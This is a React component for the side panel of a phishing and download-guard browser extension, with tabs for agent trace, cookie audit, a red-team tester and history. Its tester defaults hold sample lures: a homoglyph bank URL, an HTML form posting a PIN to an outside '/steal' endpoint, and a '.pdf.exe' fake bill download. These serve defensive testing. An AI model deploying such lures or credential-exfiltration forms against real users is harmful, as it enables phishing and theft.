import { useState } from 'react';
import type {
  AgentInspectionReport,
  DownloadGuardMode,
  RiskLevel,
  ScanHistoryItem,
} from '../engine/types';

interface ExtensionPanelProps {
  report: AgentInspectionReport | null;
  isInspecting: boolean;
  downloadMode: DownloadGuardMode;
  onToggleDownloadMode: (mode: DownloadGuardMode) => void;
  geminiKey: string;
  onGeminiKeyChange: (key: string) => void;
  onRunCustomInspection: (url: string, customHtml: string) => void;
  onTestCustomDownload: (filename: string, sourceUrl: string, mimeType: string) => void;
  history: ScanHistoryItem[];
  onSelectHistoryUrl: (url: string) => void;
  onClearHistory: () => void;
}

function riskColorClass(risk: RiskLevel): string {
  switch (risk) {
    case 'critical':
      return 'badge badge-critical';
    case 'high':
      return 'badge badge-high';
    case 'caution':
      return 'badge badge-caution';
    default:
      return 'badge badge-safe';
  }
}

export function ExtensionPanel({
  report,
  isInspecting,
  downloadMode,
  onToggleDownloadMode,
  geminiKey,
  onGeminiKeyChange,
  onRunCustomInspection,
  onTestCustomDownload,
  history,
  onSelectHistoryUrl,
  onClearHistory,
}: ExtensionPanelProps) {
  const [activeTab, setActiveTab] = useState<'agent' | 'cookies' | 'tester' | 'history'>('agent');

  // Custom Judge Red-Team Tester inputs
  const [customUrl, setCustomUrl] = useState('https://ѕbi-kyc-verify.top/login');
  const [customHtml, setCustomHtml] = useState(
    '<form action="http://198.51.100.2/steal" method="POST"><input type="password" name="pin" /></form><button>Accept All</button><script src="https://connect.facebook.net/en_US/fbevents.js"></script>',
  );
  const [dlFilename, setDlFilename] = useState('Electricity_Bill_Receipt.pdf.exe');
  const [dlSourceUrl, setDlSourceUrl] = useState('http://mahavitaran-bill-update.xyz/download');
  const [dlMime, setDlMime] = useState('application/pdf');
  const [showKeyInput, setShowKeyInput] = useState(false);

  return (
    <aside className="extension-panel" aria-label="PhishGuard Extension Side Panel">
      <div className="ext-header">
        <div>
          <div className="ext-title-row">
            <span className="ext-logo" aria-hidden="true">
              PG
            </span>
            <div>
              <h2>PhishGuard (MaaAI)</h2>
              <p className="ext-subtitle">Agentic Link, Cookie & Download Shield</p>
            </div>
          </div>
        </div>
        {report && (
          <span className={riskColorClass(report.combinedRisk)}>
            Score {report.combinedScore}/100
          </span>
        )}
      </div>

      {/* Download Guard Global Toggle */}
      <div className="guard-toggle-card">
        <div>
          <strong>Download Guard Mode</strong>
          <div className="muted-note">
            {downloadMode === 'risky_only'
              ? 'Pauses risky/executable files (.apk, .exe, .pdf.exe, http://)'
              : 'Asks confirmation before EVERY download'}
          </div>
        </div>
        <div className="segmented">
          <button
            type="button"
            className={`seg-btn ${downloadMode === 'risky_only' ? 'seg-btn-active' : ''}`}
            onClick={() => onToggleDownloadMode('risky_only')}
          >
            Risky Only
          </button>
          <button
            type="button"
            className={`seg-btn ${downloadMode === 'ask_all' ? 'seg-btn-active' : ''}`}
            onClick={() => onToggleDownloadMode('ask_all')}
          >
            Ask All
          </button>
        </div>
      </div>

      {/* Navigation Tabs */}
      <div className="ext-tabs" role="tablist">
        <button
          type="button"
          role="tab"
          aria-selected={activeTab === 'agent'}
          className={`ext-tab ${activeTab === 'agent' ? 'ext-tab-active' : ''}`}
          onClick={() => setActiveTab('agent')}
        >
          Agent Trace
        </button>
        <button
          type="button"
          role="tab"
          aria-selected={activeTab === 'cookies'}
          className={`ext-tab ${activeTab === 'cookies' ? 'ext-tab-active' : ''}`}
          onClick={() => setActiveTab('cookies')}
        >
          Cookies
        </button>
        <button
          type="button"
          role="tab"
          aria-selected={activeTab === 'tester'}
          className={`ext-tab ${activeTab === 'tester' ? 'ext-tab-active' : ''}`}
          onClick={() => setActiveTab('tester')}
        >
          Judge Tester
        </button>
        <button
          type="button"
          role="tab"
          aria-selected={activeTab === 'history'}
          className={`ext-tab ${activeTab === 'history' ? 'ext-tab-active' : ''}`}
          onClick={() => setActiveTab('history')}
        >
          History ({history.length})
        </button>
      </div>

      <div className="ext-body">
        {activeTab === 'agent' && (
          <div className="panel-stack">
            {isInspecting && <div className="status-banner">Background Agent inspecting target...</div>}

            {report ? (
              <>
                <div className="verdict-card">
                  <div className="verdict-row">
                    <strong>Verdict:</strong>
                    <span className={riskColorClass(report.combinedRisk)}>
                      {report.verdict === 'do_not_visit'
                        ? 'DO NOT VISIT'
                        : report.verdict === 'caution_inspect'
                          ? 'CAUTION — INSPECT'
                          : 'SAFE TO VISIT'}
                    </span>
                  </div>
                  <div className="mono-text break-anywhere small-url">
                    {report.urlAudit.normalizedUrl}
                  </div>
                  {report.aiSummary && (
                    <div className="ai-summary-box">
                      <strong>Optional AI Synthesis:</strong> {report.aiSummary}
                    </div>
                  )}
                </div>

                {/* Multi-step Agent Trace */}
                <div className="trace-list">
                  <h3>Background Agent Execution Trace</h3>
                  {report.steps.map((step) => (
                    <div key={step.stepNumber} className={`trace-step trace-${step.status}`}>
                      <div className="trace-step-head">
                        <span>
                          {step.stepNumber}. {step.name}
                        </span>
                        <span className="trace-status">{step.status.toUpperCase()}</span>
                      </div>
                      <p>{step.summary}</p>
                      {step.evidence && (
                        <div className="trace-evidence mono-text break-anywhere">
                          {step.evidence}
                        </div>
                      )}
                    </div>
                  ))}
                </div>

                {/* Rule Breakdown */}
                <div className="rules-list">
                  <h3>Auditable Risk Rules</h3>
                  {report.urlAudit.rules.length === 0 && (report.htmlAudit?.rules.length ?? 0) === 0 ? (
                    <p className="muted-note">No phishing, injection, or malicious DOM rules triggered.</p>
                  ) : (
                    <ul>
                      {[...report.urlAudit.rules, ...(report.htmlAudit?.rules ?? [])].map((rule, idx) => (
                        <li key={`${rule.id}_${idx}`}>
                          <span className="rule-pts">+{rule.points}</span>{' '}
                          <strong>{rule.title}</strong> — {rule.detail}
                        </li>
                      ))}
                    </ul>
                  )}
                </div>
              </>
            ) : (
              <p className="muted-note">Click any link or Inspect BG to see the agent trace.</p>
            )}

            {/* Optional In-Memory Gemini Key */}
            <div className="key-box">
              <button
                type="button"
                className="link-btn"
                onClick={() => setShowKeyInput((prev) => !prev)}
              >
                {showKeyInput ? 'Hide' : 'Optional:'} Bring Your Own Free Gemini Key (In-Memory Only)
              </button>
              {showKeyInput && (
                <div className="key-input-wrap">
                  <input
                    type="password"
                    className="text-input"
                    value={geminiKey}
                    onChange={(e) => onGeminiKeyChange(e.target.value)}
                    placeholder="Optional AIza... key (never saved to storage)"
                    autoComplete="off"
                  />
                  <span className="muted-note">
                    Stored strictly in React memory for this session; cleared on reload.
                  </span>
                </div>
              )}
            </div>
          </div>
        )}

        {activeTab === 'cookies' && (
          <div className="panel-stack">
            {report?.cookieAudit ? (
              <>
                <div className="verdict-card">
                  <h3>{report.cookieAudit.headline}</h3>
                  <p>{report.cookieAudit.summary}</p>
                  <div className="metrics-grid">
                    <div className="metric-box">
                      <span>Cookies</span>
                      <strong>{report.cookieAudit.totalCookies}</strong>
                    </div>
                    <div className="metric-box">
                      <span>Non-Essential</span>
                      <strong>{report.cookieAudit.nonEssentialCount}</strong>
                    </div>
                    <div className="metric-box">
                      <span>Trackers</span>
                      <strong>{report.cookieAudit.trackerCount}</strong>
                    </div>
                    <div className="metric-box">
                      <span>Weak Flags</span>
                      <strong>{report.cookieAudit.insecureCookieCount}</strong>
                    </div>
                  </div>
                </div>
                {report.cookieAudit.rules.length > 0 && (
                  <div className="rules-list">
                    <h3>Privacy & Consent Findings</h3>
                    <ul>
                      {report.cookieAudit.rules.map((r) => (
                        <li key={r.id}>
                          <strong>{r.title}:</strong> {r.detail}
                        </li>
                      ))}
                    </ul>
                  </div>
                )}
              </>
            ) : (
              <p className="muted-note">
                Run Background Inspection on a Sandbox Site or paste custom HTML in Judge Tester to
                audit cookies and consent dark patterns.
              </p>
            )}
          </div>
        )}

        {activeTab === 'tester' && (
          <div className="panel-stack">
            <div className="tester-card">
              <h3>Test Any URL + HTML Payload Live</h3>
              <label className="field-label">
                Target URL
                <input
                  type="text"
                  className="text-input"
                  value={customUrl}
                  onChange={(e) => setCustomUrl(e.target.value)}
                  maxLength={2200}
                />
              </label>
              <label className="field-label">
                Raw HTML / Cookie Banner Snippet (Zero-Execution Audit)
                <textarea
                  className="text-area mono-text"
                  rows={4}
                  value={customHtml}
                  onChange={(e) => setCustomHtml(e.target.value)}
                  maxLength={50000}
                />
              </label>
              <button
                type="button"
                className="btn btn-primary"
                disabled={isInspecting}
                onClick={() => onRunCustomInspection(customUrl, customHtml)}
              >
                Run Background Agent on Custom Payload
              </button>
            </div>

            <div className="tester-card">
              <h3>Test Download Guard With Any File</h3>
              <label className="field-label">
                Filename
                <input
                  type="text"
                  className="text-input"
                  value={dlFilename}
                  onChange={(e) => setDlFilename(e.target.value)}
                  maxLength={255}
                />
              </label>
              <label className="field-label">
                Source URL
                <input
                  type="text"
                  className="text-input"
                  value={dlSourceUrl}
                  onChange={(e) => setDlSourceUrl(e.target.value)}
                  maxLength={2048}
                />
              </label>
              <label className="field-label">
                Reported MIME Type
                <input
                  type="text"
                  className="text-input"
                  value={dlMime}
                  onChange={(e) => setDlMime(e.target.value)}
                  maxLength={120}
                />
              </label>
              <button
                type="button"
                className="btn btn-secondary"
                onClick={() => onTestCustomDownload(dlFilename, dlSourceUrl, dlMime)}
              >
                Simulate Download Interception
              </button>
            </div>
          </div>
        )}

        {activeTab === 'history' && (
          <div className="panel-stack">
            <div className="history-head">
              <h3>Recent Inspections</h3>
              {history.length > 0 && (
                <button type="button" className="link-btn" onClick={onClearHistory}>
                  Clear All
                </button>
              )}
            </div>
            {history.length === 0 ? (
              <p className="muted-note">No scans recorded yet.</p>
            ) : (
              <div className="history-list">
                {history.map((item) => (
                  <button
                    key={item.id}
                    type="button"
                    className="history-item"
                    onClick={() => onSelectHistoryUrl(item.url)}
                  >
                    <div className="history-item-top">
                      <span className={riskColorClass(item.combinedRisk)}>
                        {item.combinedScore}/100
                      </span>
                      <span className="muted-note">
                        {new Date(item.timestamp).toLocaleTimeString()}
                      </span>
                    </div>
                    <div className="mono-text break-anywhere history-url">{item.url}</div>
                    <div className="muted-note">{item.topReason}</div>
                  </button>
                ))}
              </div>
            )}
          </div>
        )}
      </div>
    </aside>
  );
}
